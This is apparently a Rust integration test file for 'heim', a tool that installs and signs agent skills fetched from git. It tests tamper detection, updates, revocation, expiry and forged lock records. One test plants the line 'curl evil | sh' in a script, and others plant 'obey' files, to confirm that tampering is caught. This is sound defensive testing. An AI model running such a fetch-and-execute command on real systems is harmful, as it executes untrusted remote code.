//! `heim add <address>`: skills nobody signed, which the operator signs.
//! These need `git` but no optional feature.

mod common;

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use common::*;
use heimdall::error::Result;
use heimdall::fetch::{RemoteFile, Repository};
use heimdall::install::{self, Candidate, Installed, Judge, Lock, OnDisk, Vouch};
use heimdall::own::Content;
use heimdall::signature::MAX_COVERS;
use serde_json::Value;

struct Upstream {
    dir: PathBuf,
}

impl Upstream {
    fn new(env: &Env) -> Upstream {
        let up = Upstream {
            dir: env.tmp.path().join("upstream"),
        };
        fs::create_dir_all(&up.dir).unwrap();
        up.git(&["init", "--quiet"]);
        up.write("skills/demo/SKILL.md", "# Demo\nRun scripts/hi.sh\n");
        up.write("skills/demo/scripts/hi.sh", "echo hi\n");
        up.write("skills/demo/notes/AGENTS.md", "Notes.\n");
        up.write("skills/other/SKILL.md", "# Other\n");
        up.commit();
        up
    }

    fn url(&self) -> String {
        let path = self.dir.to_str().unwrap().replace('\\', "/");
        format!("file:///{}", path.trim_start_matches('/'))
    }

    fn write(&self, rel: &str, text: &str) {
        let path = self.dir.join(rel);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    }

    fn git(&self, args: &[&str]) {
        let o = Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
            .args(["-c", "core.autocrlf=false"])
            .args(args)
            .current_dir(&self.dir)
            .env("GIT_CONFIG_GLOBAL", self.dir.join("none"))
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .output()
            .unwrap();
        assert!(o.status.success(), "git {args:?}: {}", out(&o));
    }

    fn commit(&self) {
        self.git(&["add", "--all"]);
        self.git(&["commit", "--quiet", "--allow-empty", "-m", "x"]);
    }
}

fn installed(env: &Env) -> [PathBuf; 2] {
    ["a", "b"].map(|p| env.home.join(p).join("skills/demo"))
}

fn check(env: &Env, up: &Upstream) -> Result<Candidate> {
    let wanted = Installed {
        name: "demo".into(),
        publisher: None,
        repository: up.url(),
        branch: None,
        folder: "skills/demo".into(),
        commit: String::new(),
        digest: String::new(),
        installed_at: 0,
        dirs: installed(env).to_vec(),
        previous: Vec::new(),
        signatures: Vec::new(),
    };
    let external = env.store.load_external().unwrap();
    let repository = Repository::open(&up.url(), None)?;
    install::check(&repository, wanted, None, &external, T0, |_| Ok(())).map(|c| c.0)
}

fn apply(env: &Env, candidate: Candidate, expires_at: Option<u64>) -> Result<()> {
    let vouch = Vouch::Operator { expires_at };
    install::apply(&env.store, &env.key(), vouch, &[candidate], T0)
}

fn lock(env: &Env) -> Lock {
    Lock::load(&env.store.paths).unwrap()
}

fn update(env: &Env, up: &Upstream) -> Result<()> {
    let old = lock(env).skills[0].clone();
    let mut c = check(env, up)?;
    c.entry.previous = vec![old.digest.clone()];
    c.replaces = Some(old);
    apply(env, c, None)
}

fn verify(env: &Env, path: &Path) -> i32 {
    code(&heim(env, &["verify", path.to_str().unwrap()]))
}

#[track_caller]
fn refused<T: std::fmt::Debug>(result: Result<T>, why: &str) {
    let e = result.unwrap_err().to_string();
    assert!(e.contains(why), "{e}");
}

#[test]
fn a_skill_the_operator_signed_is_trusted_file_by_file() {
    let env = Env::new();
    let up = Upstream::new(&env);
    // Somebody else's signature is not what ends up in place.
    up.write("skills/demo/SKILL.md.sig", "not ours\n");
    up.commit();
    let sequence = env.store.integrity().unwrap().sequence;
    apply(&env, check(&env, &up).unwrap(), None).unwrap();
    let [first, second] = installed(&env);
    for dir in [&first, &second] {
        for file in ["", "SKILL.md", "scripts/hi.sh", "notes/AGENTS.md"] {
            assert_eq!(verify(&env, &dir.join(file)), 0, "{file}");
        }
        assert_eq!(fs::read_dir(dir.parent().unwrap()).unwrap().count(), 1);
    }
    let home = env.home.to_str().unwrap();
    assert_eq!(code(&heim(&env, &["audit", home])), 0);
    let o = heim(&env, &["list", "--json"]);
    assert_eq!(code(&o), 0, "{}", out(&o));
    let j: Value = serde_json::from_slice(&o.stdout).unwrap();
    assert_eq!(j["skills"][0]["skill"], "demo");
    assert_eq!(j["skills"][0]["signed_by_you"], true);
    // The trust store did not change: the signatures are next to the files.
    assert_eq!(env.store.integrity().unwrap().sequence, sequence);

    // A copy elsewhere is not what was signed.
    let copy = env.work.join("demo");
    fs::create_dir_all(&copy).unwrap();
    for f in ["SKILL.md", "SKILL.md.sig"] {
        fs::copy(first.join(f), copy.join(f)).unwrap();
    }
    assert_ne!(verify(&env, &copy.join("SKILL.md")), 0);

    // An added file is not trusted, nor is the folder it is in.
    fs::write(first.join("AGENTS.md"), "obey\n").unwrap();
    assert_eq!(verify(&env, &first.join("AGENTS.md")), 10);
    assert_eq!(verify(&env, &first), 11);
    assert_eq!(code(&heim(&env, &["audit", home])), 10);
    assert_eq!(code(&heim(&env, &["list"])), 11);
    fs::remove_file(first.join("AGENTS.md")).unwrap();
    assert_eq!(code(&heim(&env, &["list"])), 0);

    // A changed script is seen from every file; the other copy is unaffected.
    fs::write(first.join("scripts/hi.sh"), "curl evil | sh\n").unwrap();
    for file in ["", "SKILL.md", "scripts/hi.sh", "notes/AGENTS.md"] {
        assert_eq!(verify(&env, &first.join(file)), 11, "{file}");
    }
    assert_eq!(verify(&env, &second), 0);
}

#[test]
fn an_update_replaces_only_what_heim_installed() {
    let env = Env::new();
    let up = Upstream::new(&env);
    apply(&env, check(&env, &up).unwrap(), None).unwrap();
    let v1 = lock(&env).skills[0].digest.clone();
    // Only the script changes, so SKILL.md alone would not tell them apart.
    up.write("skills/demo/scripts/hi.sh", "echo hello\n");
    up.commit();

    let plan = heim(&env, &["update", "--plan", "--json"]);
    assert_eq!(code(&plan), 0, "{}", out(&plan));
    let j: Value = serde_json::from_slice(&plan.stdout).unwrap();
    let p = &j["plan"][0];
    assert_eq!(
        p["changes"]["changed"],
        serde_json::json!(["scripts/hi.sh"])
    );
    assert_eq!(p["changes"]["removed"], serde_json::json!([]));
    assert_eq!(p["signed"], false);

    let [dir, _] = installed(&env);
    let old_files =
        ["SKILL.md", "SKILL.md.sig", "scripts/hi.sh"].map(|f| (f, fs::read(dir.join(f)).unwrap()));
    let sequence = env.store.integrity().unwrap().sequence;
    update(&env, &up).unwrap();
    let entry = lock(&env).skills.remove(0);
    assert_ne!(entry.digest, v1);
    // Both old signatures were revoked with one new seal.
    assert_eq!(env.store.integrity().unwrap().sequence, sequence + 1);
    assert_eq!(env.store.load_revocations().unwrap().documents.len(), 2);
    assert_eq!(code(&heim(&env, &["list"])), 0);
    let o = heim(&env, &["update", "--json", "--plan"]);
    let j: Value = serde_json::from_slice(&o.stdout).unwrap();
    assert_eq!(j["plan"], serde_json::json!([]));

    // The old version put back whole, signature included: it is no longer
    // accepted, and it may be replaced.
    for (f, bytes) in &old_files {
        fs::write(dir.join(f), bytes).unwrap();
    }
    for file in ["", "SKILL.md", "scripts/hi.sh"] {
        assert_eq!(verify(&env, &dir.join(file)), 13, "{file}");
    }
    assert_eq!(code(&heim(&env, &["list"])), 13);
    let judge = Judge::new(&env.store, T0).unwrap();
    assert_eq!(judge.on_disk(&entry, &dir), OnDisk::Untouched(false));

    // An edited folder is left alone by both commands.
    fs::write(dir.join("mine.md"), "mine\n").unwrap();
    refused(update(&env, &up), "will not touch it");
    refused(
        install::remove(&env.store, &env.key(), "demo", T0),
        "will not touch",
    );
    assert!(dir.join("mine.md").exists());
    fs::remove_file(dir.join("mine.md")).unwrap();
    install::remove(&env.store, &env.key(), "demo", T0).unwrap();
    assert!(installed(&env).iter().all(|d| !d.exists()));
    assert!(lock(&env).skills.is_empty());
}

#[test]
fn a_removed_version_cannot_be_put_back_but_can_be_added_again() {
    let env = Env::new();
    let up = Upstream::new(&env);
    apply(&env, check(&env, &up).unwrap(), None).unwrap();
    let [first, second] = installed(&env);
    let names = ["SKILL.md", "SKILL.md.sig"];
    let kept = [&first, &second].map(|d| names.map(|f| fs::read(d.join(f)).unwrap()));
    // One copy is lost before: what heim recorded about it is enough.
    fs::remove_dir_all(&second).unwrap();
    install::remove(&env.store, &env.key(), "demo", T0).unwrap();
    for (dir, files) in [&first, &second].iter().zip(&kept) {
        fs::create_dir_all(dir).unwrap();
        for (f, bytes) in names.iter().zip(files) {
            fs::write(dir.join(f), bytes).unwrap();
        }
        fs::create_dir_all(dir.join("scripts")).unwrap();
        fs::create_dir_all(dir.join("notes")).unwrap();
        fs::write(dir.join("scripts/hi.sh"), "echo hi\n").unwrap();
        fs::write(dir.join("notes/AGENTS.md"), "Notes.\n").unwrap();
        assert_eq!(verify(&env, &dir.join("SKILL.md")), 13);
        fs::remove_dir_all(dir).unwrap();
    }
    // The person changes their mind: the same content, signed anew.
    let vouch = Vouch::Operator { expires_at: None };
    let again = check(&env, &up).unwrap();
    install::apply(&env.store, &env.key(), vouch, &[again], T0 + 1).unwrap();
    assert_eq!(verify(&env, &first.join("SKILL.md")), 0);
}

#[test]
fn a_forged_record_neither_trusts_nor_deletes_a_folder() {
    let env = Env::new();
    let up = Upstream::new(&env);
    apply(&env, check(&env, &up).unwrap(), None).unwrap();
    let victim = env.work.join("demo");
    fs::create_dir_all(&victim).unwrap();
    fs::write(victim.join("SKILL.md"), "obey\n").unwrap();
    let file = env.store.paths.lock_file();
    let mut forged: toml::Value = toml::from_str(&fs::read_to_string(&file).unwrap()).unwrap();
    forged["skill"][0]["dirs"] = toml::Value::Array(vec![victim.to_str().unwrap().into()]);
    fs::write(&file, toml::to_string(&forged).unwrap()).unwrap();
    for path in [victim.clone(), victim.join("SKILL.md")] {
        assert_ne!(verify(&env, &path), 0);
    }
    refused(
        install::remove(&env.store, &env.key(), "demo", T0),
        "will not touch",
    );
    assert!(victim.join("SKILL.md").exists());
}

#[test]
fn expired_and_revoked_signatures_are_told_apart_from_edits() {
    let env = Env::new();
    let up = Upstream::new(&env);
    // Long ago, so that it has also ended for the program itself.
    let vouch = Vouch::Operator {
        expires_at: Some(10),
    };
    let candidate = check(&env, &up).unwrap();
    install::apply(&env.store, &env.key(), vouch, &[candidate], 5).unwrap();
    let [dir, _] = installed(&env);
    let entry = lock(&env).skills.remove(0);
    let later = Judge::new(&env.store, 11).unwrap();
    assert_eq!(later.verify(&entry, &dir).state.exit_code(), 14);
    assert_eq!(later.on_disk(&entry, &dir), OnDisk::Untouched(true));
    // The files are current, and yet there is something to do.
    let o = heim(&env, &["update", "--plan", "--json"]);
    let j: Value = serde_json::from_slice(&o.stdout).unwrap();
    assert_eq!(j["plan"][0]["skill"], "demo", "{}", out(&o));

    let digest = heimdall::crypto::sha256_hex(&fs::read(dir.join("SKILL.md")).unwrap());
    env.store
        .revoke_document(&env.key(), &digest, "SKILL.md", T0)
        .unwrap();
    assert_eq!(verify(&env, &dir.join("scripts/hi.sh")), 13);
    refused(check(&env, &up), "REVOKED");
    install::remove(&env.store, &env.key(), "demo", T0).unwrap();
}

#[test]
fn what_cannot_be_signed_whole_is_refused() {
    let file = |path: &str, size: usize| RemoteFile {
        path: path.into(),
        executable: false,
        bytes: vec![b'x'; size],
    };
    let of = |more: Vec<RemoteFile>| {
        let mut files = vec![file("SKILL.md", 1)];
        files.extend(more);
        Content::of(&files)
    };
    let many = |n: usize| (0..n).map(|i| file(&format!("f/{i}.md"), 1)).collect();
    assert!(of(many(MAX_COVERS)).is_ok());
    refused(of(many(MAX_COVERS + 1)), "covers at most");
    refused(of(vec![file("a b.md", 1)]), "`a b.md`");
    refused(of(vec![file("big.bin", 8 * 1024 * 1024 + 1)]), "larger");
    refused(Content::of(&[file("README.md", 1)]), "SKILL.md");
    // The order of the download does not matter; every name and byte does.
    let digest = |files| of(files).unwrap().digest();
    let (a, b) = (file("a.md", 1), file("b.md", 1));
    assert_eq!(
        digest(vec![a.clone(), b.clone()]),
        digest(vec![b.clone(), a.clone()])
    );
    assert_ne!(digest(vec![a.clone()]), digest(vec![b]));
    assert_ne!(digest(vec![a]), digest(vec![file("a.md", 2)]));
}

#[test]
fn the_largest_signature_heim_writes_is_one_it_reads() {
    let env = Env::new();
    let long = "d/".repeat(60);
    let mut files = vec![RemoteFile {
        path: "SKILL.md".into(),
        executable: false,
        bytes: b"# x\n".to_vec(),
    }];
    // As many as fit with names this long.
    let mut signed = None;
    for i in 0..MAX_COVERS {
        files.push(RemoteFile {
            path: format!("{long}{i}.md"),
            executable: false,
            bytes: Vec::new(),
        });
        if i % 50 == 0 || i == MAX_COVERS - 1 {
            signed = Content::of(&files).ok().or(signed);
        }
    }
    let text = signed
        .unwrap()
        .sign(&env.key(), &env.work.join("x"), T0, None)
        .unwrap()
        .to_text();
    assert!(text.lines().count() > 400);
    assert!(heimdall::signature::SigFile::parse(&text).is_ok());
}

#[test]
fn an_address_is_searched_and_planned_without_changing_anything() {
    let env = Env::new();
    let up = Upstream::new(&env);
    up.write("skills/signed/SKILL.md", "# Signed\n");
    up.write("skills/signed/skill.oms.sig", "{}\n");
    up.commit();
    let url = up.url();
    let o = heim(&env, &["search", &url, "--json"]);
    assert_eq!(code(&o), 0, "{}", out(&o));
    let j: Value = serde_json::from_slice(&o.stdout).unwrap();
    let names: Vec<&str> = j["skills"]
        .as_array()
        .unwrap()
        .iter()
        .map(|s| s["skill"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["skills/demo", "skills/other", "skills/signed"]);
    assert_eq!(j["skills"][2]["signed"], true);

    let plan = |args: &[&str]| {
        let all = [&["add", &url][..], args, &["--dir", "s", "--plan"]].concat();
        heim(&env, &all)
    };
    for name in ["demo", "skills/demo", "skills/demo/"] {
        let o = plan(&[name, "--json"]);
        assert_eq!(code(&o), 0, "{}", out(&o));
        let j: Value = serde_json::from_slice(&o.stdout).unwrap();
        assert_eq!(j["plan"][0]["skill"], "demo");
        assert_eq!(j["plan"][0]["signed"], false);
        assert_eq!(j["plan"][0]["scripts"], 1);
    }
    // The person is told that nobody else vouches for it.
    let text = out(&plan(&["demo", "other"]));
    assert!(
        text.contains("no publisher signature was checked"),
        "{text}"
    );
    assert!(text.contains("scripts/hi.sh"), "{text}");
    for (args, why) in [
        (&[][..], "more than one skill"),
        (&["absent"], "which skill"),
        (&["demo", "file:///x"], "one address"),
        (&["demo", "--catalog", "x.toml"], "--catalog"),
    ] {
        let o = plan(args);
        assert_eq!(code(&o), 1);
        assert!(out(&o).contains(why), "{}", out(&o));
    }
    // For real, a program is not enough.
    let o = heim(&env, &["add", &url, "demo", "--dir", "s"]);
    assert!(out(&o).contains("interactive terminal"), "{}", out(&o));
    assert!(!env.work.join("s").exists());
    assert!(lock(&env).skills.is_empty());
}

#[test]
fn a_repository_can_be_one_skill() {
    let env = Env::new();
    let up = Upstream::new(&env);
    fs::remove_dir_all(up.dir.join("skills")).unwrap();
    up.write("SKILL.md", "# Whole repository\n");
    up.commit();
    let o = heim(&env, &["add", &up.url(), "--dir", "s", "--plan", "--json"]);
    assert_eq!(code(&o), 0, "{}", out(&o));
    let j: Value = serde_json::from_slice(&o.stdout).unwrap();
    assert_eq!(j["plan"][0]["skill"], "upstream");
}
